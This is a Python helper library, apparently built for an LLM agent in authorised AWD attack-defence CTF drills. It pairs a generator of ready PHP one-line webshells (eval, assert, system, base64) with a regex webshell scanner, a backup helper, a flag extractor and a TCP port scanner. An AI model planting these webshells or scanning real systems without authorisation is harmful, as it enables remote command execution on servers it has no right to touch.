"""AWD 攻防工具库：封装高频固定套路，减少 LLM 重复造轮子。

设计参照 AWD-H1M-PRO 的「攻击/防御/探测」模块 + CHYing-agent 的「少即是多」：
通用三工具（run_cmd / run_python / submit_flag）让 LLM 自由发挥，
本库封装 AWD 里反复出现、有固定模板的动作（上马/查杀/备份/flag 提取/端口探测），
提高可靠性。

仅用于授权的 AWD 攻防演练与安全教学。不得用于未授权系统。
"""
import os
import re
import shutil
import socket


# ---------------------------------------------------------------------------
# 攻击：一句话木马生成
# ---------------------------------------------------------------------------
WEBSHELLS = {
    "php_eval": '<?php @eval($_POST["{pwd}"]);?>',
    "php_assert": '<?php @assert($_POST["{pwd}"]);?>',
    "php_system": '<?php system($_POST["{pwd}"]);?>',
    "php_base64": '<?php @eval(base64_decode($_POST["{pwd}"]));?>',
}


def gen_webshell(style: str = "php_eval", pwd: str = "cmd") -> str:
    """生成一句话木马。style 见 WEBSHELLS 的键。"""
    tpl = WEBSHELLS.get(style)
    if tpl is None:
        raise ValueError(f"未知木马类型：{style}，可选 {list(WEBSHELLS)}")
    return tpl.format(pwd=pwd)


# ---------------------------------------------------------------------------
# 防御：木马查杀
# ---------------------------------------------------------------------------
_DANGEROUS = [
    r"eval\s*\(", r"assert\s*\(", r"system\s*\(", r"exec\s*\(",
    r"passthru\s*\(", r"shell_exec\s*\(", r"proc_open\s*\(",
    r"base64_decode\s*\(", r"\$_(GET|POST|REQUEST|COOKIE)",
]
_DANGEROUS_RE = re.compile("|".join(_DANGEROUS), re.IGNORECASE)


def is_suspicious(content: str) -> bool:
    """判断代码是否可疑（含危险函数/超全局变量）。"""
    return bool(_DANGEROUS_RE.search(content or ""))


def scan_webshells(directory: str):
    """扫描目录下可疑脚本文件，返回可疑文件路径列表。"""
    hits = []
    exts = (".php", ".php5", ".phtml", ".jsp", ".asp", ".aspx")
    for root, _, files in os.walk(directory):
        for fn in files:
            if not fn.lower().endswith(exts):
                continue
            path = os.path.join(root, fn)
            try:
                with open(path, "r", encoding="utf-8", errors="ignore") as f:
                    content = f.read()
            except OSError:
                continue
            if is_suspicious(content):
                hits.append(path)
    return hits


# ---------------------------------------------------------------------------
# 防御：目录备份（AWD 开局第一步）
# ---------------------------------------------------------------------------
def backup_dir(src: str, dest: str = None) -> str:
    """备份目录。dest 默认 src + '_backup' 后缀。返回备份路径。"""
    if dest is None:
        dest = src.rstrip("/\\") + "_backup"
    shutil.copytree(src, dest)
    return dest


# ---------------------------------------------------------------------------
# 批量 flag：从文本提取
# ---------------------------------------------------------------------------
# 通用 flag 形式：任意前缀{内容}（flag{}/ctf{}/TSGCTF{} 等）。
# \b 边界防止在长前缀里误匹配子串（旧正则 (?:flag|ctf) 会把 TSGCTF{...} 错误提取成 CTF{...}）。
FLAG_RE = re.compile(r"\b[A-Za-z0-9_]{1,32}\{[^}\s]{1,100}\}")


def extract_flags(text: str):
    """从文本提取 flag（flag{...} / ctf{...}），去重返回列表。

    兼容传入文件路径：Agent 常写 extract_flags('D:/.../hint.py')；
    若参数是已存在的文件路径（且不像文本），读文件内容后再提取，避免静默返回 []。
    """
    src = text or ""
    if isinstance(src, str) and "\n" not in src and len(src) < 400:
        try:
            import os as _os
            if _os.path.isfile(src):
                with open(src, "r", encoding="utf-8", errors="replace") as _f:
                    src = _f.read()
        except OSError:
            pass
    seen, out = set(), []
    for m in FLAG_RE.findall(src):
        if m not in seen:
            seen.add(m)
            out.append(m)
    return out


# ---------------------------------------------------------------------------
# 侦察：轻量端口扫描（TCP connect，无外部依赖）
# ---------------------------------------------------------------------------
def scan_ports(host: str, ports, timeout: float = 1.0):
    """扫描 host 的端口，返回开放的端口列表。ports 可传列表或 '80,443' 字符串。"""
    if isinstance(ports, str):
        ports = [int(p) for p in ports.replace(",", " ").split() if p.strip().isdigit()]
    open_ports = []
    for port in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        try:
            if s.connect_ex((host, port)) == 0:
                open_ports.append(port)
        finally:
            s.close()
    return open_ports
